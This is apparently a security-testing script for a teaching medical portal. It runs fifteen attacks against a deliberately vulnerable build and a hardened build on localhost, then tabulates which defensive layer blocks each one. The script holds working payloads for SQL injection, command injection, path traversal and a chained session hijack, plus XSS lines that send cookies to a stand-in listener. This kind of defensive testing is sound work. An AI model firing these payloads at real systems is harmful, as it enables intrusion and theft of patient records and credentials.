"""Fire every attack payload at the vulnerable and the secure portal and print a results table.

    python attacks.py              # starts both servers itself, runs TC1-TC15, stops them
    python attacks.py --attach     # use servers you already started on 5001 / 5002
    python attacks.py --ablation   # also re-run with each layer switched off in turn

Safety: this script only talks to 127.0.0.1 / localhost and refuses anything else.
Results are also written to results/test_results.md, .csv and (with --ablation) ablation.md.
"""
import argparse
import csv
import json
import os
import re
import statistics
import subprocess
import sys
import time
from html import unescape
from pathlib import Path
from urllib.parse import urlparse

import requests

import db
import otp
from layers import verify_chain

BASE_DIR = Path(__file__).resolve().parent
RESULTS = BASE_DIR / "results"
ALLOWED_HOSTS = {"127.0.0.1", "localhost"}

if os.name == "nt":
    os.system("")  # turn on ANSI colours in the Windows console
sys.stdout.reconfigure(errors="replace")
RED, GREEN, YELLOW, CYAN, GREY, BOLD, RESET = ("\033[91m", "\033[92m", "\033[93m", "\033[96m",
                                               "\033[90m", "\033[1m", "\033[0m")


# --------------------------------------------------------------------------- servers
class Target:
    def __init__(self, name, port, mode, disable=()):
        self.name, self.port, self.mode, self.disable = name, port, mode, list(disable)
        self.base = f"http://127.0.0.1:{port}"
        self.logfile = BASE_DIR / "logs" / f"security_{port}.log"
        self.proc = None
        self._offset = 0
        assert urlparse(self.base).hostname in ALLOWED_HOSTS, "refusing to attack a non-local host"

    def start(self):
        (BASE_DIR / "logs").mkdir(exist_ok=True)
        cmd = [sys.executable, str(BASE_DIR / "app.py"), "--mode", self.mode, "--port", str(self.port)]
        if self.disable:
            cmd += ["--disable", *self.disable]
        out = open(BASE_DIR / "logs" / f"server_{self.port}.out", "w", encoding="utf-8")
        self.proc = subprocess.Popen(cmd, stdout=out, stderr=subprocess.STDOUT, cwd=BASE_DIR)
        self.wait_up()

    def wait_up(self, timeout=20):
        deadline = time.time() + timeout
        while time.time() < deadline:
            try:
                if requests.get(self.base + "/login", timeout=1).status_code == 200:
                    self._offset = self.logfile.stat().st_size if self.logfile.exists() else 0
                    return
            except requests.ConnectionError:
                pass
            time.sleep(0.3)
        raise SystemExit(f"{self.name} did not start on {self.base}; see logs/server_{self.port}.out")

    def stop(self):
        if self.proc:
            self.proc.terminate()
            self.proc.wait(timeout=10)

    def new_events(self):
        """Security-log lines written since the last call (empty if L5 is off)."""
        time.sleep(0.05)
        if not self.logfile.exists():
            return []
        with self.logfile.open(encoding="utf-8") as fh:
            fh.seek(self._offset)
            data = fh.read()
            self._offset = fh.tell()
        return [json.loads(line) for line in data.splitlines() if line.strip()]


# --------------------------------------------------------------------------- helpers
def token_from(html):
    m = re.search(r'name="csrf_token" value="([^"]*)"', html)
    return m.group(1) if m and m.group(1) else None


def login(base, user, pw):
    s = requests.Session()
    tok = token_from(s.get(base + "/login").text)
    data = {"username": user, "password": pw}
    if tok:
        data["csrf_token"] = tok
    r = s.post(base + "/login", data=data)
    if urlparse(r.url).path == "/mfa":
        # The legitimate doctor has the phone, so the harness answers the second factor.
        post_form(s, base + "/mfa", base + "/mfa", {"code": otp.totp(db.TOTP_SECRETS[user])})
    return s


def post_form(s, page_url, action_url, data):
    """Load the page first (as a real user would) so a CSRF token is sent if the form has one."""
    tok = token_from(s.get(page_url).text)
    if tok:
        data = dict(data, csrf_token=tok)
    return s.post(action_url, data=data)


def result(outcome, evidence, status, by=None):
    """by: layers that stopped the attack when the proof is in the response, not the log
    (security headers, escaping, HttpOnly). run_suite uses it if no log line says so."""
    return {"outcome": outcome, "evidence": evidence, "status": status, "by": by or []}


# --------------------------------------------------------------------------- test cases
def tc1_sqli_tautology(base):
    s = login(base, "dr_tran", "tran123")
    r = s.get(base + "/search", params={"q": TESTS[0]["payload"]})
    if "Bob Nguyen" in r.text:
        return result("EXPLOITED", "listed another doctor's patients (Bob Nguyen, Dana Lee)", r.status_code)
    return result("BLOCKED", f"HTTP {r.status_code}, no extra rows", r.status_code)


def tc2_sqli_union(base):
    s = login(base, "dr_tran", "tran123")
    r = s.get(base + "/search", params={"q": TESTS[1]["payload"]})
    if "dr_patel" in r.text:
        what = "plaintext passwords" if "patel123" in r.text else "password hashes"
        return result("EXPLOITED", f"dumped users table: usernames + {what}", r.status_code)
    return result("BLOCKED", f"HTTP {r.status_code}, users table not returned", r.status_code)


def tc3_cmd_injection(base):
    s = login(base, "dr_tran", "tran123")
    r = post_form(s, base + "/export", base + "/export", {"patient": TESTS[2]["payload"]})
    text = unescape(r.text)
    if "CMD_INJECTION_OK" in text:
        m = re.search(r"CMD_INJECTION_OK\s*\n\s*([^\n<]+)", text)
        who = m.group(1).strip() if m else "?"
        return result("EXPLOITED", f"server ran attacker command (whoami -> {who})", r.status_code)
    return result("BLOCKED", f"HTTP {r.status_code}, command not executed", r.status_code)


def tc4_stored_xss(base):
    attacker = login(base, "alice", "alice123")
    r = post_form(attacker, base + "/records/1", base + "/records/1/notes", {"body": TESTS[3]["payload"]})
    if r.status_code >= 400:
        return result("BLOCKED", f"note rejected, HTTP {r.status_code}", r.status_code)
    victim = login(base, "dr_tran", "tran123")       # the doctor opens the record
    page = victim.get(base + "/records/1")
    csp = "script-src 'self'" in page.headers.get("Content-Security-Policy", "")
    if "<script>fetch(" in page.text:
        if csp:
            return result("NEUTRALISED", "script stored raw, but CSP blocks inline scripts", page.status_code)
        httponly = any(c.has_nonstandard_attr("HttpOnly") for c in victim.cookies)
        note = " (HttpOnly hides cookie)" if httponly else ""
        return result("EXPLOITED", "script runs in the doctor's browser" + note, page.status_code)
    if "&lt;script&gt;" in page.text:
        return result("NEUTRALISED", "stored, but rendered as harmless text (escaped)", page.status_code)
    return result("BLOCKED", "payload not present", page.status_code)


def tc5_idor(base):
    s = login(base, "alice", "alice123")
    r = s.get(base + "/records/2")
    if "Bob Nguyen" in r.text:
        diag = "diagnosis visible" if "lymphoma" in r.text else "record visible"
        return result("EXPLOITED", f"Alice read Bob's record ({diag})", r.status_code)
    return result("BLOCKED", f"HTTP {r.status_code}", r.status_code)


def tc6_csrf(base):
    s = login(base, "alice", "alice123")
    # A forged cross-site form cannot read the victim's CSRF token, so it posts without one.
    r = s.post(base + "/records/1/notes", data={"body": TESTS[5]["payload"]})
    if "Forged by evil.example" in s.get(base + "/records/1").text:
        return result("EXPLOITED", "note saved without a CSRF token", r.status_code)
    return result("BLOCKED", f"HTTP {r.status_code}, note not saved", r.status_code)


def tc8_sqli_waf_bypass(base):
    """Same goal as TC1, but written to slip past the L1 blocklist (no quote-digit pair, no comment)."""
    s = login(base, "dr_tran", "tran123")
    r = s.get(base + "/search", params={"q": payload("TC8")})
    if "Bob Nguyen" in r.text:
        return result("EXPLOITED", "listed another doctor's patients despite the WAF", r.status_code)
    return result("BLOCKED", f"HTTP {r.status_code}, no extra rows", r.status_code)


def tc9_stolen_password(base):
    """Credential stuffing: the attacker has dr_tran's real password (leaked elsewhere) but not the phone."""
    s = requests.Session()
    tok = token_from(s.get(base + "/login").text)
    data = {"username": "dr_tran", "password": "tran123"}
    if tok:
        data["csrf_token"] = tok
    r = s.post(base + "/login", data=data)
    if urlparse(r.url).path == "/mfa":
        post_form(s, base + "/mfa", base + "/mfa", {"code": "000000"})  # a guess
    r = s.get(base + "/dashboard")
    if "Chloe Martin" in r.text:
        return result("EXPLOITED", "signed in as Dr Tran with the password alone", r.status_code)
    return result("BLOCKED", "password accepted, but the one-time code was required and the guess failed",
                  r.status_code)


def tc7_bruteforce(base):
    s = requests.Session()
    guesses = ["123456", "password", "tran2026", "qwerty", "letmein", "admin", "tran1234", "welcome"]
    for i, guess in enumerate(guesses, 1):
        tok = token_from(s.get(base + "/login").text)
        data = {"username": "dr_tran", "password": guess}
        if tok:
            data["csrf_token"] = tok
        r = s.post(base + "/login", data=data)
        if r.status_code == 429:
            return result("BLOCKED", f"locked out after {i - 1} more guesses (HTTP 429; limit is 5 failed "
                                     f"logins per IP per minute, shared with the earlier tests)", 429)
    return result("EXPLOITED", f"{len(guesses)} password guesses accepted with no throttling", r.status_code)


# --------------------------------------------------------------------------- extra attacks (A7, A8), probes (P1-P3) and the chain
def tc10_path_traversal(base):
    """A7: climb out of exports/ and download the AES key that protects the PII columns (L4)."""
    key = db.load_key()  # make sure the asset exists, as it would on a real server
    key_text = (db.DATA_DIR / "pii.key").read_text(encoding="utf-8").strip()
    s = login(base, "dr_tran", "tran123")
    r = s.get(base + "/exports/download", params={"file": payload("TC10")})
    if key_text and key_text in r.text:
        return result("EXPLOITED", f"downloaded data/pii.key ({len(key) * 8}-bit AES key for the "
                                   "encrypted Medicare numbers and diagnoses)", r.status_code)
    return result("BLOCKED", f"HTTP {r.status_code}, key file not returned", r.status_code)


def tc11_mass_assignment(base):
    """P1: a patient adds role=doctor to the profile form and becomes a doctor."""
    s = login(base, "alice", "alice123")
    post_form(s, base + "/profile", base + "/profile", {"display_name": "Alice Walker", "role": "doctor"})
    r = s.get(base + "/search")
    if r.status_code == 200 and "Search my patients" in r.text:
        return result("EXPLOITED", "patient alice set her own role to doctor; doctor-only pages "
                                   "(search, export) now open", r.status_code)
    return result("BLOCKED", f"role unchanged, doctor pages still HTTP {r.status_code}", r.status_code)


def tc12_open_redirect(base):
    """P2: a phishing link to the real login page that sends the user on to evil.example afterwards."""
    s = requests.Session()
    tok = token_from(s.get(base + "/login", params={"next": payload("TC12")}).text)
    data = {"username": "alice", "password": "alice123", "next": payload("TC12")}
    if tok:
        data["csrf_token"] = tok
    r = s.post(base + "/login", data=data, allow_redirects=False)  # never follow: evil.example is not ours
    where = r.headers.get("Location", "")
    if urlparse(where).hostname == "evil.example":
        return result("EXPLOITED", f"after a real login the portal redirected to {where}", r.status_code)
    return result("BLOCKED", f"redirected to {where or '(none)'} on the portal itself", r.status_code)


def tc13_user_enumeration(base):
    """A8: tell real usernames from fake ones by the error message or by the response time."""
    def attempt(user):
        s = requests.Session()
        tok = token_from(s.get(base + "/login").text)
        data = {"username": user, "password": "not-the-password"}
        if tok:
            data["csrf_token"] = tok
        t0 = time.perf_counter()
        r = s.post(base + "/login", data=data)
        return r, (time.perf_counter() - t0) * 1000
    real, t_real = attempt("dr_patel")
    fake, t_fake = attempt("dr_nobody")
    msg = lambda r: (re.search(r'class="error">([^<]*)<', r.text) or [None, ""])[1]
    if real.status_code == 429 or fake.status_code == 429:
        return result("BLOCKED", "login rate limit reached before the probe finished (HTTP 429)", 429)
    gap = t_real - t_fake
    if msg(real) != msg(fake):
        return result("EXPLOITED", f"different messages: '{msg(fake)}' vs '{msg(real)}'", real.status_code)
    if abs(gap) > 40:
        return result("EXPLOITED", f"same message, but a real username takes {t_real:.0f} ms and a fake "
                                   f"one {t_fake:.0f} ms (timing leak)", real.status_code)
    return result("BLOCKED", f"same message and similar time ({t_real:.0f} vs {t_fake:.0f} ms)",
                  real.status_code, by=["L3"])


def tc14_clickjacking(base):
    """P3: can evil.example load the record page in an invisible iframe?"""
    s = login(base, "alice", "alice123")
    r = s.get(base + "/records/1")
    by = []
    if r.headers.get("X-Frame-Options", "").upper() in ("DENY", "SAMEORIGIN"):
        by.append("L1")
    if "frame-ancestors 'none'" in r.headers.get("Content-Security-Policy", ""):
        by.append("L2")
    if not by:
        return result("EXPLOITED", "no X-Frame-Options or frame-ancestors: the record page can be framed "
                                   "under a fake button", r.status_code)
    names = {"L1": "X-Frame-Options: DENY", "L2": "CSP frame-ancestors 'none'"}
    return result("BLOCKED", "browser refuses to frame it (" + ", ".join(names[b] for b in by) + ")",
                  r.status_code, by=by)


def tc15_chain(base):
    """Kill chain: stored XSS -> stolen doctor cookie -> replayed session -> OS command injection.

    Each step needs the one before it, so the result names the first step that failed
    and the layer responsible. A stolen post-MFA cookie also skips the second factor.
    """
    port = urlparse(base).port
    marker = f"CHAIN{int(time.time() * 1000) % 100000}"
    script = f"<script>new Image().src='http://127.0.0.1:9999/c?'+document.cookie//{marker}</script>"
    alice = login(base, "alice", "alice123")
    r = post_form(alice, base + "/records/1", base + "/records/1/notes", {"body": script})
    if r.status_code >= 400:
        return result("BLOCKED", f"broken at step 1/4: note with script rejected (HTTP {r.status_code})",
                      r.status_code)
    doctor = login(base, "dr_tran", "tran123")
    page = doctor.get(base + "/records/1")
    if script not in page.text:
        return result("BLOCKED", "broken at step 2/4: script stored but shown as text (escaped)",
                      page.status_code, by=["L2"])
    if "script-src 'self'" in page.headers.get("Content-Security-Policy", ""):
        return result("BLOCKED", "broken at step 2/4: CSP stops the inline script from running",
                      page.status_code, by=["L2"])
    jar = [c for c in doctor.cookies if c.name == f"portal_session_{port}"]
    if not jar or jar[0].has_nonstandard_attr("HttpOnly"):
        return result("BLOCKED", "broken at step 3/4: script runs, but the HttpOnly cookie is hidden from it",
                      page.status_code, by=["L1"])
    attacker = requests.Session()  # a different client that only has the stolen cookie
    attacker.cookies.set(jar[0].name, jar[0].value)
    r = post_form(attacker, base + "/export", base + "/export", {"patient": payload("TC3")})
    if "CMD_INJECTION_OK" in unescape(r.text):
        return result("EXPLOITED", "all 4 steps: patient note -> doctor cookie -> replayed session (MFA "
                                   "skipped) -> command ran on the server", r.status_code)
    if "Export lab results" not in r.text and r.status_code == 200:
        return result("BLOCKED", "broken at step 4/4: stolen cookie not accepted", r.status_code)
    return result("BLOCKED", f"broken at step 4/4: session hijacked, but the command injection was stopped "
                             f"(HTTP {r.status_code})", r.status_code)


TESTS = [
    {"id": "TC1", "attack": "A1 SQLi (tautology)", "payload": "' OR '1'='1' --", "fn": tc1_sqli_tautology},
    {"id": "TC2", "attack": "A1 SQLi (UNION)",
     "payload": "x' UNION SELECT id, username, password, role, display_name FROM users --", "fn": tc2_sqli_union},
    {"id": "TC3", "attack": "A2 OS command inj.", "payload": "P001 & echo CMD_INJECTION_OK & whoami",
     "fn": tc3_cmd_injection},
    {"id": "TC4", "attack": "A3 Stored XSS",
     "payload": "<script>fetch('http://127.0.0.1:9999/steal?c='+document.cookie)</script>", "fn": tc4_stored_xss},
    {"id": "TC5", "attack": "A4 IDOR", "payload": "GET /records/2 as alice (owns /records/1)", "fn": tc5_idor},
    {"id": "TC6", "attack": "A5 CSRF", "payload": "Forged by evil.example (POST, no token)", "fn": tc6_csrf},
    {"id": "TC7", "attack": "A6 Brute force", "payload": "8 wrong passwords for dr_tran", "fn": tc7_bruteforce},
    {"id": "TC8", "attack": "A1 SQLi (WAF bypass)", "payload": "x' OR name LIKE '%", "fn": tc8_sqli_waf_bypass},
    {"id": "TC9", "attack": "A6 Stolen password", "payload": "dr_tran / tran123 (leaked), no phone",
     "fn": tc9_stolen_password},
    {"id": "TC10", "attack": "A7 Path traversal", "payload": "../data/pii.key", "fn": tc10_path_traversal},
    {"id": "TC11", "attack": "P1 Mass assignment", "payload": "POST /profile display_name=...&role=doctor",
     "fn": tc11_mass_assignment},
    {"id": "TC12", "attack": "P2 Open redirect", "payload": "https://evil.example/portal-login",
     "fn": tc12_open_redirect},
    {"id": "TC13", "attack": "A8 Username enum.", "payload": "dr_patel vs dr_nobody, wrong password",
     "fn": tc13_user_enumeration},
    {"id": "TC14", "attack": "P3 Clickjacking", "payload": "<iframe src=/records/1> on evil.example",
     "fn": tc14_clickjacking},
    {"id": "TC15", "attack": "Chain XSS>hijack>RCE", "payload": "note script -> doctor cookie -> /export",
     "fn": tc15_chain},
]


def payload(test_id):
    return next(t["payload"] for t in TESTS if t["id"] == test_id)


def run_suite(target):
    rows = {}
    target.new_events()  # discard startup noise
    # The brute-force test locks this client out of /login for 60 s, so it always runs last.
    for t in sorted(TESTS, key=lambda t: t["fn"] is tc7_bruteforce):
        try:
            res = t["fn"](target.base)
        except requests.RequestException as exc:
            res = result("ERROR", str(exc)[:60], 0)
        events = target.new_events()
        res["blocked_by"] = sorted({e["layer"] for e in events if e["action"] == "blocked"})
        res["detected_by"] = sorted({e["layer"] for e in events if e["action"] in ("detected", "alert")})
        if res["outcome"] == "NEUTRALISED" and not res["blocked_by"]:
            res["blocked_by"] = ["L2"]  # escaping / CSP happens in the response, not in the log
        if res["outcome"] != "EXPLOITED" and not res["blocked_by"] and res.get("by"):
            res["blocked_by"] = res["by"]  # headers / HttpOnly / escaping: proof is in the response
        res["log"] = next((e for e in events if e["action"] == "blocked"), None) or \
            next((e for e in events if e["action"] in ("detected", "alert")), None)
        rows[t["id"]] = res
    return rows


def log_integrity(target):
    """Verify the secure server's hash-chained log, then show that editing one line is detected."""
    if not target.logfile.exists() or not target.logfile.stat().st_size:
        return None
    key = db.load_log_key()
    lines = target.logfile.read_text(encoding="utf-8").splitlines()
    ok, n, msg = verify_chain(key, lines)
    idx = next((i for i, l in enumerate(lines) if '"action": "blocked"' in l), 0)
    rec = json.loads(lines[idx])
    rec["user"] = "someone_else"
    tampered = lines[:idx] + [json.dumps(rec, ensure_ascii=False)] + lines[idx + 1:]
    t_ok, _, t_msg = verify_chain(key, tampered)
    return {"ok": ok, "msg": msg, "tamper_detected": not t_ok, "tamper_msg": t_msg}


def benchmark(target, n=40):
    s = login(target.base, "dr_tran", "tran123")
    times = []
    for _ in range(n):
        t0 = time.perf_counter()
        s.get(target.base + "/search", params={"q": "Alice"})
        times.append((time.perf_counter() - t0) * 1000)
    return statistics.median(times)


# --------------------------------------------------------------------------- output
def colour(outcome):
    return {"EXPLOITED": RED, "BLOCKED": GREEN, "NEUTRALISED": GREEN, "ERROR": YELLOW}.get(outcome, "")


def short(s, n):
    return s if len(s) <= n else s[: n - 3] + "..."


def print_table(vuln, sec):
    cols = [("Test", 4), ("Attack", 20), ("Payload", 34), ("Vulnerable mode", 16), ("Secure mode", 12),
            ("Blocked by", 10), ("Extra alerts", 12)]
    line = "+".join("-" * (w + 2) for _, w in cols)
    print(BOLD + " | ".join(h.ljust(w) for h, w in cols) + RESET)
    print(line)
    for t in TESTS:
        v, s = vuln[t["id"]], sec[t["id"]]
        cells = [t["id"], t["attack"], short(t["payload"], 34), v["outcome"], s["outcome"],
                 ", ".join(s["blocked_by"]) or "-", ", ".join(x for x in s["detected_by"]) or "-"]
        out = []
        for (h, w), c in zip(cols, cells):
            txt = short(c, w).ljust(w)
            if h in ("Vulnerable mode", "Secure mode"):
                txt = colour(c) + txt + RESET
            out.append(txt)
        print(" | ".join(out))
    print()
    print(BOLD + "Evidence" + RESET)
    for t in TESTS:
        v, s = vuln[t["id"]], sec[t["id"]]
        print(f"  {t['id']}  vulnerable: {colour(v['outcome'])}{v['evidence']}{RESET}")
        print(f"        secure:     {colour(s['outcome'])}{s['evidence']}{RESET}")
        if s["log"]:
            e = s["log"]
            print(f"        {GREY}log: [{e['layer']}][{e['action'].upper()}] {e['event']} "
                  f"user={e['user']} detail={short(e['detail'], 70)!r}{RESET}")


def write_results(vuln, sec, bench, integrity=None):
    RESULTS.mkdir(exist_ok=True)
    with (RESULTS / "test_results.csv").open("w", newline="", encoding="utf-8") as fh:
        w = csv.writer(fh)
        w.writerow(["test", "attack", "payload", "vulnerable_outcome", "vulnerable_evidence",
                    "secure_outcome", "secure_evidence", "blocked_by", "logged_by", "log_line"])
        for t in TESTS:
            v, s = vuln[t["id"]], sec[t["id"]]
            w.writerow([t["id"], t["attack"], t["payload"], v["outcome"], v["evidence"], s["outcome"],
                        s["evidence"], " ".join(s["blocked_by"]), " ".join(s["detected_by"]),
                        json.dumps(s["log"]) if s["log"] else ""])
    md = ["| Test | Attack | Payload | Vulnerable mode | Secure mode | Blocking layer(s) | Logged by |",
          "|---|---|---|---|---|---|---|"]
    for t in TESTS:
        v, s = vuln[t["id"]], sec[t["id"]]
        md.append(f"| {t['id']} | {t['attack']} | `{t['payload'].replace('|', '&#124;')}` | "
                  f"{v['outcome']}: {v['evidence']} | {s['outcome']}: {s['evidence']} | "
                  f"{', '.join(s['blocked_by']) or '-'} | {', '.join(s['detected_by']) or '-'} |")
    if bench:
        md += ["", f"Median latency of a normal search request (40 requests): vulnerable "
                   f"{bench[0]:.1f} ms, secure {bench[1]:.1f} ms, overhead {bench[1] - bench[0]:+.1f} ms."]
    if integrity:
        md += ["", f"Security log integrity (L5 hash chain): {integrity['msg']}. After changing the user "
                   f"name on one blocked event: {'detected' if integrity['tamper_detected'] else 'NOT detected'} "
                   f"({integrity['tamper_msg']})."]
    (RESULTS / "test_results.md").write_text("\n".join(md) + "\n", encoding="utf-8")


def ablation(start_port):
    configs = [("All layers on", [])] + [(f"{L} off", [L]) for L in ("L1", "L2", "L3", "L4", "L5")] \
        + [("L1+L3 off", ["L1", "L3"])]
    matrix = {}
    for i, (label, disabled) in enumerate(configs):
        tgt = Target(label, start_port + i, "secure", disabled)
        print(f"{GREY}  starting secure server with {label} on port {tgt.port} ...{RESET}")
        tgt.start()
        try:
            matrix[label] = run_suite(tgt)
        finally:
            tgt.stop()
    print()
    print(BOLD + "Layer ablation: secure mode with layers switched off" + RESET)
    head = "Test".ljust(5) + "".join(label.ljust(17) for label, _ in configs)
    print(BOLD + head + RESET)
    md = ["| Test | " + " | ".join(l for l, _ in configs) + " |", "|---" * (len(configs) + 1) + "|"]
    for t in TESTS:
        cells, mdcells = [], []
        for label, _ in configs:
            r = matrix[label][t["id"]]
            tag = r["outcome"][:7] if r["outcome"] != "NEUTRALISED" else "NEUTRAL"
            layer = ",".join(r["blocked_by"]) if r["outcome"] != "EXPLOITED" else ",".join(r["detected_by"])
            txt = f"{tag} {layer or '(no log)'}" if r["outcome"] != "EXPLOITED" else \
                f"EXPLOIT{' (det ' + layer + ')' if layer else ''}"
            cells.append(colour(r["outcome"]) + short(txt, 16).ljust(17) + RESET)
            mdcells.append(txt)
        print(t["id"].ljust(5) + "".join(cells))
        md.append(f"| {t['id']} {t['attack']} | " + " | ".join(mdcells) + " |")
    md += ["", "BLOCKED Lx = stopped first by layer x; NEUTRAL = stored but rendered harmless; "
               "EXPLOIT (det L5) = attack worked but monitoring raised an alert; (no log) = blocked "
               "but L5 is off, so nothing records which layer stopped it.",
           "TC6 with L2 off: a real browser would still refuse to send the Strict SameSite cookie "
           "cross-site (L1); this script cannot simulate a browser, so it reports the worst case."]
    RESULTS.mkdir(exist_ok=True)
    (RESULTS / "ablation.md").write_text("\n".join(md) + "\n", encoding="utf-8")


def main():
    ap = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("--attach", action="store_true", help="use servers already running on 5001/5002")
    ap.add_argument("--vuln-port", type=int, default=5001)
    ap.add_argument("--secure-port", type=int, default=5002)
    ap.add_argument("--ablation", action="store_true", help="also run with each layer disabled in turn")
    ap.add_argument("--no-bench", action="store_true", help="skip the latency measurement")
    args = ap.parse_args()

    vuln = Target("vulnerable", args.vuln_port, "vulnerable")
    sec = Target("secure", args.secure_port, "secure")
    started = []
    try:
        for tgt in (vuln, sec):
            if args.attach:
                tgt.wait_up(timeout=3)
            else:
                print(f"{GREY}  starting {tgt.name} server on {tgt.base} ...{RESET}")
                tgt.start()
                started.append(tgt)
        print(f"\n{BOLD}Running {len(TESTS)} test cases against both modes (localhost only){RESET}\n")
        v_rows = run_suite(vuln)
        s_rows = run_suite(sec)
        bench = None
        if not args.no_bench:
            bench = (benchmark(vuln), benchmark(sec))
        print_table(v_rows, s_rows)
        exploited_v = sum(r["outcome"] == "EXPLOITED" for r in v_rows.values())
        stopped_s = sum(r["outcome"] in ("BLOCKED", "NEUTRALISED") for r in s_rows.values())
        print(f"\n{BOLD}Summary:{RESET} vulnerable mode {RED}{exploited_v}/{len(TESTS)} exploited{RESET}, "
              f"secure mode {GREEN}{stopped_s}/{len(TESTS)} stopped{RESET}.")
        if bench:
            print(f"Median search latency: vulnerable {bench[0]:.1f} ms, secure {bench[1]:.1f} ms "
                  f"(overhead {bench[1] - bench[0]:+.1f} ms).")
        integrity = log_integrity(sec)
        if integrity:
            c = GREEN if integrity["ok"] and integrity["tamper_detected"] else RED
            print(f"Security log integrity (L5): {c}{integrity['msg']}; edited line "
                  f"{'detected' if integrity['tamper_detected'] else 'NOT detected'}{RESET} "
                  f"{GREY}({integrity['tamper_msg']}){RESET}")
        write_results(v_rows, s_rows, bench, integrity)
        print(f"{GREY}Saved results/test_results.md and results/test_results.csv{RESET}")
    finally:
        for tgt in started:
            tgt.stop()

    if args.ablation:
        print()
        ablation(start_port=5010)
        print(f"{GREY}Saved results/ablation.md{RESET}")


if __name__ == "__main__":
    main()
